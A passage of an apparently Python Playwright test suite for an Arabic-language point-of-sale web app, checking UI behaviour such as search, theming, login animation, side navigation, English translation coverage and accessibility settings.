      q('#pt .spgi[data-id=g1]').click();out.push(rows(),qs('#pt .spc button').length);
      typ('قميص');out.push(rows());typ('');q('#pt .spc button[data-id=c2]').click();out.push(rows());
      key('Escape');out.push(qs('#pt .spgi').length,V.bg);
      key('ArrowDown');key('Enter');out.push(rows());key('Enter');out.push(V.cart.map(l=>l.id).join(),V.sa);
      typ('حزام');out.push(rows());typ('');
      document.dispatchEvent(new KeyboardEvent('keydown',{key:'F4',bubbles:true}));out.push(qs('#pt .spgi').length);
      D.meta.grp={};render(true);out.push(qs('#pt .spgi b').map(b=>b.textContent).join());return out}""")
    assert r == ['رسمي:2 مادة,كاجوال:1 مادة,بدون مجموعة:1 مادة', 'بنطلون,قميص', 3, 'قميص', 'بنطلون', 3, None, 'صفر', 'z', False, 'حزام', 3,
                 'بناطيل,قمصان,هوديات,بدون صنف'], r

@test('فتح البرنامج بدون رمشة: الشاشة مخفية لحد آخر ملف، وبتظهر بالتصميم المختار وبالأيقونات النهائية من أول مرة')
def t_no_flash(pg):
    pg.add_init_script("""localStorage.setItem('look','dk');localStorage.setItem('shopdata',JSON.stringify({meta:{ui:{look:'dk'}}}));window.__rdy=null;
      new MutationObserver(()=>{const r=document.documentElement;if(r.classList.contains('rdy')&&!window.__rdy)window.__rdy={look:r.dataset.look||'',
      ic:[...document.querySelectorAll('#snv .snv-rail svg')].map(s=>s.outerHTML).join('')}}).observe(document,{attributes:true,subtree:true,attributeFilter:['class']})""")
    pg.reload(); pg.wait_for_timeout(2500)
    r = pg.evaluate("""()=>{const R=document.documentElement,out=[window.__rdy&&window.__rdy.look,
      !!window.__rdy&&window.__rdy.ic==[...document.querySelectorAll('#snv .snv-rail svg')].map(s=>s.outerHTML).join('')&&window.__rdy.ic.length>0];
      R.classList.remove('rdy');out.push(getComputedStyle(document.body).visibility);R.classList.add('rdy');out.push(getComputedStyle(document.body).visibility);
      V.mr=false;D.meta.ui={};applyUI();out.push(R.dataset.look||'');V.mr=true;applyUI();out.push(R.dataset.look||'',localStorage.getItem('look'));return out}""")
    assert r == ['dk', True, 'hidden', 'visible', 'dk', '', ''], r

@test('حالة الاتصال بشريط شاشة البيع: أخضر متصل، أحمر لما ينقطع النت أو يفشل الحفظ، وما في شريط عائم')
def t_conn_status(pg):
    r = pg.evaluate("""()=>{V.li=true;A.tab({id:'pos'});const q=s=>document.querySelector(s),out=[];const st=()=>{const c=q('.stat .cnn');return c.className+'|'+c.textContent+'|'+q('.sbr .cst').classList.contains('off')};
      out.push(st());db={collection:()=>({})};window.SBR={};render(true);out.push(st());
      window.SBOFF=true;sbStatus();out.push(st());sbQ.q=[{t:'x'}];sbStatus();out.push(st());
      window.SBOFF=false;sbQ.q=[{t:'x',err:'permission denied'}];sbStatus();out.push(st(),q('.stat .cnn').title);
      sbQ.q=[];render(true);out.push(st(),!!document.getElementById('sbs'));db=null;window.SBR=null;return out}""")
    assert r == ['cnn mut|● محلي|false', 'cnn ok|● متصل|false', 'cnn bad|● غير متصل|true', 'cnn bad|● غير متصل · 1 بالانتظار|true',
                 'cnn bad|● تعذر الحفظ على السحابة · 1 بالانتظار|true', 'permission denied', 'cnn ok|● متصل|false', False], r

@test('التصميم الليلي: شاشة الدخول غامقة، العنوان والحقول واضحة، والبطاقة زجاج فوق دوائر متحركة (v316)')
def t_dark_lock(pg):
    pg.evaluate("""async()=>{saveUI({look:'dk'});D.meta.staff={on:true,u:1,list:{o:{name:'إياد',role:'manager',h:await pinHash('1234'),active:true}}};
      localStorage.removeItem('lgu');V.li=false;V.lgm='';render(true)}""")
    pg.wait_for_timeout(900); pg.fill('#lgp', '12')
    r = pg.evaluate("""()=>{const q=s=>document.querySelector(s);
      const lum=c=>{let m=c.match(/[0-9.]+/g).map(Number);if(c.startsWith('color('))m=m.map(x=>x*255);return Math.round(.299*m[0]+.587*m[1]+.114*m[2])};
      const bg=Math.max(lum(getComputedStyle(q('#lg'),'::before').backgroundColor),getComputedStyle(q('#lg')).backgroundColor=='rgba(0, 0, 0, 0)'?0:lum(getComputedStyle(q('#lg')).backgroundColor)),i=q('#lgp');
      return [bg<40,lum(getComputedStyle(q('#lg h3')).color)>200,lum(getComputedStyle(i).color)>200,(c=>{const m=c.match(/[0-9.]+/g).map(Number);return lum(c)*(m.length>3?m[3]:1)})(getComputedStyle(i).backgroundColor)<90,
        document.querySelectorAll('#lg .korb').length,q('#lgu').value,getComputedStyle(q('#lg .kb')).borderRadius]}""")
    assert r == [True, True, True, True, 2, 'إياد', '28px'], r

@test('استجابة الكبسات: الزر بيصغر لحظة الضغط وبضل مكبوس طول ما الماوس نازل (بكل التصاميم)، والكبسة بتشتغل والتركيز بيرجع للبحث')
def t_press(pg):
    out = []
    for look in ['', 'dk']:
        pg.evaluate("""l=>{saveUI({look:l});V.li=true;V.ret=false;A.tab({id:'pos'});A.add({id:'a'});render(true);document.querySelector('#q').focus()}""", look)
        pg.wait_for_timeout(300)
        for sel in ['.qa button.rg', '#snv .snv-i:not(.cur)']:
            if sel.startswith('#snv'): pg.evaluate("()=>A.snt()"); pg.wait_for_timeout(500)
            bx = pg.query_selector(sel).bounding_box()
            pg.mouse.move(bx['x'] + bx['width'] / 2, bx['y'] + bx['height'] / 2); pg.wait_for_timeout(250)
            if sel.startswith('#snv'): pg.evaluate("()=>{window.__tab=A.tab;A.tab=()=>{}}")
            pg.mouse.down(); pg.wait_for_timeout(250)
            r = pg.evaluate("""s=>{const e=document.querySelector(s),c=getComputedStyle(e);
              return [e.matches(':active'),c.transform!='none'&&+c.transform.split('(')[1].split(',')[0]<0.975,c.transitionDuration.split(',')[0]]}""", sel)
            pg.mouse.up(); pg.mouse.move(5, 400); pg.wait_for_timeout(250)
            if sel.startswith('#snv'): pg.evaluate("()=>{A.tab=window.__tab;A.snc()}")
            r.append(pg.evaluate("()=>[V.ret,document.activeElement.id]") if sel.startswith('.qa') else None)
            out.append([look, sel] + r)
        pg.evaluate("()=>{V.ret=false}")
    exp = []
    for look in ['', 'dk']:
        exp += [[look, '.qa button.rg', True, True, '0.1s', [True, 'q']], [look, '#snv .snv-i:not(.cur)', True, True, '0.1s', None]]
    assert out == exp, out

EN_COL = r"""(w)=>{const AR=/[؀-ۿ]/,data=[];for(const c of Object.keys(D))for(const x of Object.values(D[c]||{}))if(x&&typeof x=='object')for(const f of ['name','n','nm','sup','cust','note','cat'])if(typeof x[f]=='string'&&x[f])data.push(x[f]);
  data.sort((a,b)=>b.length-a.length);const out=[];const t=document.createTreeWalker(document.body,NodeFilter.SHOW_TEXT|NodeFilter.SHOW_ELEMENT);let n;
  while(n=t.nextNode()){if(n.nodeType==3){const p=n.parentNode,v=n.nodeValue.trim();if(!v||!AR.test(v)||/SCRIPT|STYLE|TEXTAREA/.test(p.nodeName)||p.closest('[data-noi18n],.lt'))continue;
    let r=v;for(const d of data)r=r.split(d).join('');if(AR.test(r))out.push(w+': '+v)}
   else if(!n.closest('[data-noi18n]'))for(const a of ['placeholder','title','aria-label']){const v=n.getAttribute(a);if(v&&AR.test(v)){let r=v;for(const d of data)r=r.split(d).join('');if(AR.test(r))out.push(w+' @'+a+': '+v)}}}
  document.dispatchEvent(new KeyboardEvent('keydown',{key:'Escape',bubbles:true}));const m=document.getElementById('m');if(m)m.style.display='none';V.F=null;return out}"""

def en_left(pg, steps):
    pg.evaluate("()=>{saveUI({lang:'en'});I18N.sync('en');V.li=true;const k=document.getElementById('bkbar');if(k)k.remove()}")
    out = []
    for w, js in steps:
        try:
            pg.evaluate('()=>{' + js + '}')
        except Exception as x:
            out.append(w + ' ERROR ' + str(x).split('\n')[0])
        pg.wait_for_timeout(150)
        out += [x for x in pg.evaluate(EN_COL, w) if x not in out]
    pg.evaluate("()=>{saveUI({lang:'ar'});I18N.sync('ar')}")
    return out

@test('الإنجليزي: الرئيسية وشاشة البيع ونوافذها كلها إنجليزي (غير أسماء المواد)، والتاريخ إنجليزي، ونص رسالة واتساب ما بيتغيّر')
def t_en_pos(pg):
    left = en_left(pg, [
        ['home', "V.tab='home';render(true)"],
        ['pos', "V.tab='pos';V.cart=[];A.add({id:'a'});render(true)"],
        ['ret', "V.ret=true;render(true)"],
        ['disc', "V.ret=false;render(true);document.querySelector('[data-a=disc]').click()"],
        ['custom', "render(true);document.querySelector('[data-a=custom]').click()"],
        ['F4', "render(true);document.dispatchEvent(new KeyboardEvent('keydown',{key:'F4',bubbles:true}))"]])
    extra = pg.evaluate("""async()=>{saveUI({lang:'en'});I18N.sync('en');V.tab='home';render(true);await new Promise(r=>setTimeout(r,80));const o=[];
      const day=new Date().toLocaleDateString('en-GB',{weekday:'long'});if(!document.body.textContent.includes(day))o.push('date not English');
      const ta=document.createElement('textarea');ta.textContent='أهلاً من المحل';document.body.appendChild(ta);await new Promise(r=>setTimeout(r,80));
      if(ta.value!='أهلاً من المحل')o.push('textarea changed: '+ta.value);ta.remove();saveUI({lang:'ar'});I18N.sync('ar');return o}""")
    assert left + extra == [], (left + extra)[:15]

@test('الإنجليزي: الفواتير والصندوق والأرشيف وسجل التعديلات وشاشات الفواتير (بيع/مرتجع/مشتريات) كلها إنجليزي')
def t_en_inv(pg):
    pg.evaluate("""()=>{put('invs','e1',{no:7,ts:Date.now()-60e3,sh:'s1',lines:[{id:'a',q:1,p:15}],total:15,pay:{cash:15}});
      put('invs','e2',{no:1,ret:1,ts:Date.now()-30e3,sh:'s1',lines:[{id:'a',q:1,p:15}],total:15,pay:{cash:15}})}""")
    left = en_left(pg, [
        ['inv', "V.tab='inv';V.inv=null;render(true)"],
        ['inv detail', "V.tab='inv';V.inv='e1';render(true)"],
        ['inv return', "V.tab='inv';V.inv='e2';render(true)"],
        ['box', "V.inv=null;V.tab='box';render(true)"],
        ['expense', "V.tab='box';render(true);document.querySelector('[data-a=bxexp]').click()"],
        ['arv', "V.tab='arv';render(true)"],
        ['ivf', "V.tab='ivf';V.F=null;render(true)"],
        ['ivf sal', "V.tab='ivf';A.ivk({id:'sal'});render(true)"],
        ['ivf ret', "V.tab='ivf';A.ivk({id:'ret'});render(true)"],
        ['ivf pur', "V.tab='ivf';A.ivk({id:'pur'});render(true)"]])
    assert left == [], left[:15]

@test('الإنجليزي: المواد والمخزون والمشتريات والجرد والتصفية الجردية كلها إنجليزي')
def t_en_stock(pg):
    left = en_left(pg, [
        ['items', "V.tab='items';V.cat='';render(true)"],
        ['stock', "V.tab='stock';render(true)"],
        ['buy', "V.tab='buy';render(true)"],
        ['buy new', "V.tab='buy';render(true);const b=document.querySelector('[data-a=pnewi]');if(b)b.click()"],
        ['stk', "V.tab='stk';render(true)"],
        ['stk count', "V.tab='stk';render(true);const b=document.querySelector('[data-a=stkgo]');if(b)b.click()"]])
    assert left == [], left[:15]

@test('الإنجليزي: كل شاشات الإعدادات (المحاسبة والفواتير، إعدادات النظام، القوائم) والتقارير والملصقات والاستيراد كلها إنجليزي')
def t_en_settings(pg):
    pg.evaluate("()=>{window.claude=undefined}")
    steps = [[t, "V.tab='%s';V.F=null;render(true)" % t] for t in pg.evaluate("()=>T.map(t=>t[0])")]
    # v287: أوامر الإعدادات صارت بالقائمة الجانبية (بدل الشريط)
    for k in pg.evaluate("()=>{render(true);return [...document.querySelectorAll('#snv .snv-i[data-a=sngo]')].map(b=>b.dataset.id).filter(k=>/^[@=#]/.test(k))}"):
        steps.append(['set ' + k, "V.tab='set';V.rbon=false;V.sv=null;V.F=null;render(true);snGo('%s')" % k])
    left = en_left(pg, steps)
    # v315: انشالوا أوامر رمز الدخول ورمز الأقسام وحساب الإعدادات (3) فصار العدد 35
    assert len(steps) >= 35 and left == [], (len(steps), left[:15])

@test('الإنجليزي: رسائل المتصفح (confirm) كمان بتطلع إنجليزي')
def t_en_confirm(pg):
    r = pg.evaluate("""()=>{saveUI({lang:'en'});I18N.sync('en');V.li=true;const got=[],c0=window.confirm;window.confirm=m=>{got.push(m);return false};
      try{V.tab='ivf';A.ivk({id:'sal'});V.F.dirty=true;A.ivk({id:'ret'})}finally{window.confirm=c0;V.F=null;saveUI({lang:'ar'});I18N.sync('ar')}return got}""")
    assert len(r) == 1 and not any('؀' <= ch <= 'ۿ' for ch in r[0]), r

@test('حركة النوافذ: النافذة بتكبر من مكان الكبسة، ولما تسكّر بتطلع نسخة شكلية بتصغر وبتنشال، والنافذة الحقيقية بتتسكّر فوراً (بكل التصاميم)')
def t_modal_motion(pg):
    out = []
    for look in ['', 'lg', 'dk']:
        pg.evaluate("l=>{saveUI({look:l});V.li=true;V.tab='pos';V.cart=[];A.add({id:'a'});render(true)}", look)
        pg.wait_for_timeout(200)
        bx = pg.query_selector('[data-a=disc]').bounding_box()
        pg.mouse.click(bx['x'] + bx['width'] / 2, bx['y'] + bx['height'] / 2); pg.wait_for_timeout(120)
        r = pg.evaluate("""()=>{const m=document.getElementById('m'),b=m.querySelector('.box'),o=b.style.transformOrigin.split(' ').map(parseFloat);
          return [getComputedStyle(m).display, o.length==2 && o[1]>b.offsetHeight]}""")
        pg.keyboard.press('Escape'); pg.wait_for_timeout(30)
        r += pg.evaluate("""()=>{const g=document.querySelectorAll('#m.mgh');const m=document.getElementById('m');
          return [m.style.display, g.length, g.length?g[0].querySelectorAll('[id],[data-a]').length:-1, document.querySelectorAll('#m [data-pt]').length==document.querySelectorAll('#m:not(.mgh) [data-pt]').length]}""")
        pg.wait_for_timeout(350)
        r.append(pg.evaluate("()=>document.querySelectorAll('#m.mgh').length"))
        out.append(r)
    assert out == [['flex', True, 'none', 1, 0, True, 0]] * 3, out

@test('الخطوط: التباعد حسب الحجم (عناوين أضيق، صغير أوسع)، أسطر العناوين أضيق، والأرقام بعرض ثابت — بكل التصاميم')
def t_typo(pg):
    out = []
    for look in ['', 'lg', 'dk']:
        out.append(pg.evaluate("""l=>{saveUI({look:l,lang:'en'});I18N.sync('en');V.li=true;V.tab='pos';V.cart=[];A.add({id:'a'});render(true);
          const ls=e=>{const c=getComputedStyle(e),v=c.letterSpacing;return v=='normal'?0:parseFloat(v)/parseFloat(c.fontSize)};
          const h=document.querySelector('#main h3'),sm=document.querySelector('#main small'),p=document.createElement('p');document.querySelector('#main').appendChild(p);
          const co=document.querySelector('button.co'),hc=getComputedStyle(h);
          const r=[ls(h)<0, ls(sm)>0, Math.abs(ls(p))<0.001, parseFloat(hc.lineHeight)/parseFloat(hc.fontSize)<=1.25, getComputedStyle(co).fontVariantNumeric, getComputedStyle(document.body).fontVariantNumeric];
          p.remove();saveUI({lang:'ar'});I18N.sync('ar');return r}""", look))
    assert out == [[True, True, True, True, 'tabular-nums', 'tabular-nums']] * 3, out

@test('راحة العين: تقليل الشفافية = أسطح صلبة بدون ضباب، تباين أعلى = حدود واضحة، تقليل الحركة = النافذة بتظهر بشفافية بس — بكل التصاميم')
def t_a11y(pg):
    cdp = pg.context.new_cdp_session(pg)
    out = []
    try:
        for look in ['', 'lg', 'dk']:
            pg.evaluate("l=>{saveUI({look:l});V.li=true;V.tab='pos';V.cart=[];A.add({id:'a'});render(true)}", look)
            row = []
            for name, val in [('prefers-reduced-transparency', 'reduce'), ('prefers-contrast', 'more'), ('prefers-reduced-motion', 'reduce')]:
                cdp.send('Emulation.setEmulatedMedia', {'features': [{'name': name, 'value': val}]})
                pg.wait_for_timeout(80)
                if name == 'prefers-reduced-motion':
                    row.append(pg.evaluate("""()=>{document.querySelector('[data-a=disc]').click();const b=document.querySelector('#m .box'),a=getComputedStyle(b).animationName;
                      document.dispatchEvent(new KeyboardEvent('keydown',{key:'Escape',bubbles:true}));return a}"""))
                else:
                    row.append(pg.evaluate("""()=>{const c=getComputedStyle(document.querySelector('#main .card,#main .pr')),n=getComputedStyle(document.querySelector('#snv .snv-rail'));
                      return [!/rgba\\(.*,\\s*0?\\.\\d+\\)/.test(c.backgroundColor) && c.backgroundColor!='rgba(0, 0, 0, 0)', n.backdropFilter, c.outlineStyle]}"""))
            out.append(row)
    finally:
        cdp.send('Emulation.setEmulatedMedia', {'features': []})
    assert out == [[[True, 'none', 'none'], [True, 'none', 'solid'], 'x35op']] * 3, out

@test('القائمة الجانبية: شريط 64px بجنب الشاشة وما بيغطي البيع، الشعار بيثبّتها 290px وبتزق الشاشة، بتتسكّر بزرها وEsc، بتضل مفتوحة لما تختار، بتتذكّر، وبتنقلب بالإنجليزي')
def t_snv(pg):
    pg.set_viewport_size({'width': 1366, 'height': 900})
    r = pg.evaluate("""async()=>{const w=ms=>new Promise(r=>setTimeout(r,ms));V.li=true;localStorage.setItem('snv','');
      V.tab='pos';V.cart=[];A.add({id:'a'});render(true);await w(900);
      const q=s=>document.querySelector(s),op=()=>q('#snv').classList.contains('open'),rail=q('#snv .snv-rail').getBoundingClientRect(),main=q('#main .pos').getBoundingClientRect();
      const out=[Math.round(rail.width),Math.round(innerWidth-rail.right),main.right<=rail.left];
      q('#snv .snv-logo').click();await w(600);const pn=q('#snv .snv-panel').getBoundingClientRect();
      out.push(op(),Math.round(pn.width),Math.round(innerWidth-pn.right),q('#main .pos').getBoundingClientRect().right<=pn.left+1,localStorage.getItem('snv'),getComputedStyle(q('#snv .snv-scrim')).display);
      render(true);out.push(op());
      q('#snv .snv-x').click();out.push(op());
      A.snt();document.dispatchEvent(new KeyboardEvent('keydown',{key:'Escape',bubbles:true}));out.push(op(),V.tab);
      A.snt();q('#snv .snv-i[data-id=items]').click();out.push(op(),V.tab,q('#snv .snv-ri.cur').dataset.id,localStorage.getItem('snv'));
      saveUI({lang:'en'});I18N.sync('en');render(true);await w(50);
      out.push(Math.round(q('#snv .snv-rail').getBoundingClientRect().left),q('#snv .snv-i[data-id=items]').textContent.trim(),q('#snv .snv-ri[data-id="^stock"]').getAttribute('aria-label'));
      saveUI({lang:'ar'});I18N.sync('ar');A.snc();A.tab({id:'pos'});return out}""")
    assert r == [64, 12, True, True, 290, 12, True, '1', 'none', True, False, False, 'pos', True, 'items', '^stock', '1', 12, 'Groups and categories', 'Warehouse'], r

@test('القائمة الجانبية: فيها كل شاشات البرنامج وأوامره، عدّاد فواتير اليوم، مفتاح الوضع الليلي بيبدّل بين الليلي والنهاري، وأوامر الإعدادات للمدير بس')
def t_snv_items(pg):
    r = pg.evaluate("""async()=>{V.li=true;put('invs','b1',{no:5,ts:Date.now()-60e3,sh:'s1',lines:[{id:'a',q:1,p:15}],total:15,pay:{cash:15}});render(true);
      const q=s=>document.querySelector(s),ids=[...document.querySelectorAll('#snv .snv-i[data-a=sngo]')].map(b=>b.dataset.id);
      const tabs=T.map(t=>t[0]).filter(t=>!['debt','ivf'].includes(t));
      const out=[tabs.filter(k=>!ids.includes(k)),['@kpipg','@invr','=sal','=ret','@pgset','@sbpg','@zerosales'].filter(k=>!ids.includes(k)),!!q('#snv .snv-ri[data-id=inv] .snv-dot'),q('#snv .snv-i[data-id=inv] .snv-n').textContent];
      const vt=()=>new Promise(r=>setTimeout(r,900));saveUI({look:''});render(true);q('#snv .snv-nt').click();await vt();out.push(UI().look,q('#snv .snv-nt').getAttribute('aria-checked'));q('#snv .snv-nt').click();await vt();out.push(UI().look);
      put('meta','staff',{on:true,u:1,list:{c:{name:'سامي',role:'cashier',h:'y',n:4,active:true},m:{name:'م',role:'manager',h:'x',n:4,active:true}}});V.staff={id:'c',name:'سامي',role:'cashier'};
      A.tab({id:'pos'});snGo('@pgset');out.push(V.tab,!!q('#admu'));V.staff={id:'m',name:'م',role:'manager'};snGo('@pgset');out.push(V.tab);return out}""")
    assert r == [[], [], True, '1', 'dk', 'true', '', 'pos', False, 'set'], r

@test('الليلي: أسماء المواد وأسعارها بنتائج البحث واضحة، وتغيير اللون بيغيّر خلفية الثيم والتوهّج والألواح (مش بس الأزرار)')
def t_theme_color(pg):
    r = pg.evaluate("""()=>{saveUI({look:'dk'});V.li=true;A.tab({id:'pos'});put('items','zz1',{name:'قميص تجربة',p:10,q:3});put('items','zz2',{name:'قميص تجربة 2',p:12,q:3});const q=document.querySelector('#q');q.value='قميص تجربة';q.dispatchEvent(new Event('input',{bubbles:true}));
      const lum=c=>{const m=c.match(/[0-9.]+/g).map(Number);return .299*m[0]+.587*m[1]+.114*m[2]};const row=document.querySelector('#pt .irow:not(.act)')||document.querySelector('#pt .irow');
      const out=[lum(getComputedStyle(row.querySelector('.ftx b')).color)>200,lum(getComputedStyle(row.querySelector('.ip')).color)>200,lum(getComputedStyle(row.querySelector('.ftx small')).color)>120];
      const th=()=>[getComputedStyle(document.documentElement).backgroundColor,getComputedStyle(document.body,'::after').backgroundImage.length,getComputedStyle(document.querySelector('#main .pr')).backgroundColor];
      saveUI({pri:'#c8e65a'});const a=th();saveUI({pri:'#ff3b30'});const b=th();saveUI({look:''});const c=th();saveUI({pri:'#c8e65a'});const d=th();
      out.push(a[0]!=b[0],a[2]!=b[2],c[0]!=d[0]);saveUI({look:''});return out}""")
    assert r == [True, True, True, True, True, True], r

@test('ترتيب شاشة البيع (v371): المجموع أكبر رقم ومكتوب مرة، أزرار السلة 32 (و44 باللمس)، الحذف بعيد عن المجموع بالتلفون، الستة بسطر واحد عالكبيرة، التاريخ مرة وحدة، وما في إشي بيركب على إشي حتى بأسعار الآلاف')
def t_pos_tidy(pg):
    pg.evaluate("""()=>{V.li=true;V.ret=false;V.disc=null;V.cpre=null;saveUI({look:''});put('items','tp1',{name:'بلوزة صوف قبة جولف سادة YAMAK-24-25',price:1250,cost:5,qty:50,tag:1133});A.tab({id:'pos'});V.cart=[];A.add({id:'tp1'});A.add({id:'tp1'});render(true);
      const s=document.createElement('style');s.id='tpf';s.textContent='.pos *{font-family:"DejaVu Sans",sans-serif!important}';document.head.append(s)}""")   # خط عريض: السعر لازم يدخل بأي خط من المظهر
    out = []
    for w, h in ((1920, 950), (1366, 650), (1024, 768), (390, 844), (360, 740)):
        pg.set_viewport_size({'width': w, 'height': h}); pg.wait_for_timeout(700)
        out.append(pg.evaluate("""()=>{const q=s=>document.querySelector('.pos '+s),r=s=>q(s).getBoundingClientRect(),fs=s=>parseFloat(getComputedStyle(q(s)).fontSize),hit=(a,b)=>a.left<b.right-1&&b.left<a.right-1&&a.top<b.bottom-1&&b.top<a.bottom-1;
          const P=['.qc','.pbt','.lt2','.rmb','.nm'].map(s=>r('.ln '+s)),B=[];P.forEach((a,i)=>P.forEach((b,j)=>j>i&&hit(a,b)&&B.push(i+'-'+j)));
          const lt=q('.ln .lt2');return [B,lt.scrollWidth<=lt.clientWidth+1,fs('.co b'),Math.round(r('.qc button').height),new Set([...document.querySelectorAll('.qa button')].map(b=>Math.round(b.getBoundingClientRect().top))).size,document.documentElement.scrollWidth<=innerWidth]}"""))
    pg.set_viewport_size({'width': 1280, 'height': 720})
    r = pg.evaluate("""()=>{const T=()=>document.querySelector('.pr').textContent,n=(s,x)=>s.split(x).length-1,o=[n(T(),M(tot())),/المجموع الفرعي/.test(T())];V.disc={t:'v',v:5};render(true);o.push(/المجموع الفرعي/.test(T()),T().includes(M(2495)),T().includes(M(5)));
      V.disc=null;const d=fd(Date.now()).slice(0,10);render(true);o.push(n(document.querySelector('#main').textContent,d));V.cart=[];render(true);document.getElementById('tpf').remove();return o}""")
    assert out == [[[], True, 28, 32, 1, True], [[], True, 28, 32, 2, True], [[], True, 28, 32, 2, True], [[], True, 28, 44, 1, True], [[], True, 28, 44, 1, True]], out
    assert r == [2, False, True, True, True, 1], r

@test('شاشة البيع: زر الدفع لحاله زجاج بلون الثيم المختار (بالثيمين)، وإغلاق الصندوق هادي زي باقي الأزرار (v371)، وزر المرتجع بيضل أحمر')
def t_pay_color(pg):
    r = pg.evaluate("""()=>{V.li=true;V.ret=false;A.tab({id:'pos'});A.add({id:'a'});const out=[];
      const bg=s=>getComputedStyle(document.querySelector(s)).backgroundImage;
      for(const l of ['','dk'])for(const c of ['#c8e65a','#ff3b30']){saveUI({look:l,pri:c});render(true);
        const m=c=='#ff3b30'?'srgb 1 0.231373 0.188235':'srgb 0.784314 0.901961 0.352941';out.push(bg('.pr .co').includes(m)&&!bg('.qa [data-a=close]').includes(m)&&bg('.qa [data-a=close]')==bg('.qa [data-a=prt]'))}
      V.ret=true;saveUI({pri:'#c8e65a'});render(true);const co=document.querySelector('.pr .co');out.push(co.classList.contains('rt'),!bg('.pr .co').includes('srgb 0.784314 0.901961 0.352941'));
      V.ret=false;saveUI({look:''});return out}""")
    assert r == [True, True, True, True, True, True], r

@test('شاشة الدخول بحركات: العناصر بتطلع ورا بعض، حلقة ضو حوالين الخانة، الغلط بيهزّ البطاقة، الصح بيقلب الزر ✓ وبيفتح البيع؛ وتقليل الحركة بيوقفها، وزر الدفع بالمرتجع أحمر زجاجي (v316)')
def t_keypad_ret(pg):
    pg.evaluate("""async()=>{D.meta.staff={on:true,u:1,list:{o:{name:'إياد',role:'manager',h:await pinHash('1234'),active:true}}};
      localStorage.removeItem('lgu');localStorage.removeItem('pinlock');V.li=false;V.lgm='';render(true)}""")
    pg.wait_for_timeout(100)
    a = pg.evaluate("""()=>{const d=s=>parseFloat(getComputedStyle(document.querySelector(s)).animationDelay);
      return [getComputedStyle(document.querySelector('#lg .kb>.kl')).animationName.split(',')[0].trim(),d('#lg .kb>:nth-child(2)')<d('#lg .kb>:nth-child(4)'),document.activeElement.id]}""")
    pg.wait_for_timeout(800)
    b = pg.evaluate("()=>getComputedStyle(document.querySelector('#lgp').closest('.kf'),'::after').opacity")
    pg.type('#lgp', '99'); c = pg.evaluate("()=>document.querySelector('#lgp').closest('.kf').classList.contains('ty')")
    pg.click('#lg [data-k=eye]'); c = [c, pg.evaluate("()=>document.querySelector('#lgp').type")]
    pg.fill('#lgp', '9999'); pg.click('#lg [data-k=ok]'); pg.wait_for_selector('#lg .kb.sh', timeout=5000)
    d = pg.evaluate("()=>[document.querySelector('#lg .kb').classList.contains('sh'),document.querySelector('#lg .kmsg').textContent,document.querySelector('#lgp').value,V.li]")
    pg.fill('#lgp', '1234'); pg.click('#lg [data-k=ok]'); pg.wait_for_selector('#lg .kb.ok', timeout=5000)
    e = pg.evaluate("()=>[document.querySelector('#lg .kb').classList.contains('ok'),document.querySelector('#lg').classList.contains('out'),!!document.querySelector('#lg .kok svg'),V.li]")
    pg.wait_for_timeout(900)
    e += pg.evaluate("()=>[V.li,V.tab,document.querySelector('#lg').style.display]")
    pg.emulate_media(reduced_motion='reduce')
    pg.evaluate("()=>{A.logout()}"); pg.wait_for_timeout(100)
    f = [pg.evaluate("()=>getComputedStyle(document.querySelector('#lg .kb')).animationName")]
    pg.fill('#lgp', '1234'); pg.click('#lg [data-k=ok]'); pg.wait_for_timeout(400)
    f.append(pg.evaluate("()=>V.li"))
    g = pg.evaluate("""()=>{saveUI({look:'dk'});V.ret=true;A.tab({id:'pos'});A.add({id:'a'});render(true);const bg=s=>getComputedStyle(document.querySelector(s)).backgroundImage;
      const r=bg('.pr .co.rt')==bg('.qa button.rg.on')&&/linear-gradient/.test(bg('.pr .co.rt'));V.ret=false;saveUI({look:''});render(true);localStorage.removeItem('pinlock');return r}""")
    assert a == ['kin', True, 'lgp'], a
    assert b == '1', b
    assert c == [False, 'text'], c  # v342: ما في حركة مع كل حرف
    assert d == [True, 'اسم المستخدم أو كلمة المرور غير صحيحة', '', False], d
    assert e == [True, True, True, False, True, 'pos', 'none'], e
    assert f == ['none', True], f
    assert g is True, g

@test('ترحيل الثيم الجديد (th3) بينحفظ مرة وحدة بس حتى لو الشاشة انرسمت كذا مرة، والزجاج القديم بيصير نهاري')
def t_th3_once(pg):
    r = pg.evaluate("""async()=>{const u=D.meta.ui||{};D.meta.ui={...u,th3:0,look:'lg',pri:'#007aff'};V.th3=0;let n=0;const p0=window.put;
      window.put=(c,id,o)=>{if(c=='meta'&&id=='ui')n++;return p0(c,id,o)};try{for(let i=0;i<5;i++)applyUI();await new Promise(r=>setTimeout(r,30))}finally{window.put=p0}
      return [n,UI().th3,UI().pri,UI().look||'']}""")
    assert r == [1, 1, '#c8e65a', ''], r

@test('الثيمات القديمة انشالت: إعدادات الصفحة وشاشة التثبيت فيها التصميم (نهاري/ليلي) واللون مرة وحدة بس، وما في ثيمات قديمة أو مظهر فاتح/داكن')
def t_no_old_skins(pg):
    r = pg.evaluate("""()=>{V.li=true;A.tab({id:'set'});V.sv='page';render(true);const q=s=>document.querySelectorAll(s).length;
      const out=[typeof window.SKINS,typeof A.skin,typeof A.pth,q('#main .skg'),q('#main .lkg'),q('#main .acg'),q('#main [data-a=pth]'),document.documentElement.hasAttribute('data-skin')];
      A.pres();out.push(UI().pri);V.swm=true;A.setupwiz&&A.setupwiz();const m=document.getElementById('m');out.push(m.querySelectorAll('.lkg').length,m.querySelectorAll('.skg').length);m.style.display='none';V.swm=false;return out}""")
    assert r == ['undefined', 'undefined', 'undefined', 0, 1, 1, 0, False, '#c8e65a', 1, 0], r

@test('اسم الشركة: إذا مش مكتوب بالإعدادات ما بيطلع ولا اسم (لا GRAND ولا غيره) بالرئيسية والقائمة والفاتورة والمشتريات وإغلاق الصندوق، وإذا انكتب بيطلع بكلهم')
def t_company_name(pg):
    r = pg.evaluate("""()=>{V.li=true;const inv={no:7,ts:Date.now(),lines:[{id:'a',q:1,p:15}],total:15,pay:{cash:15}},pur={no:3,ts:Date.now(),lines:[{id:'a',q:1,p:5}],total:5};
      const all=()=>{A.tab({id:'home'});render(true);return [document.querySelector('#main').textContent,document.querySelector('#snv .snv-co').textContent,rcHtml(inv),purHtml(pur),closeHtml(curShift()||{id:'x',ts:Date.now()},(curShift()||{}).id)].join('|')};
      const out=[];saveUI({co:''});out.push(/GRAND/.test(all()));saveUI({co:'MYSHOP'});const t=all();out.push((t.match(/MYSHOP/g)||[]).length>=5);saveUI({co:''});return out}""")
    assert r == [False, True], r

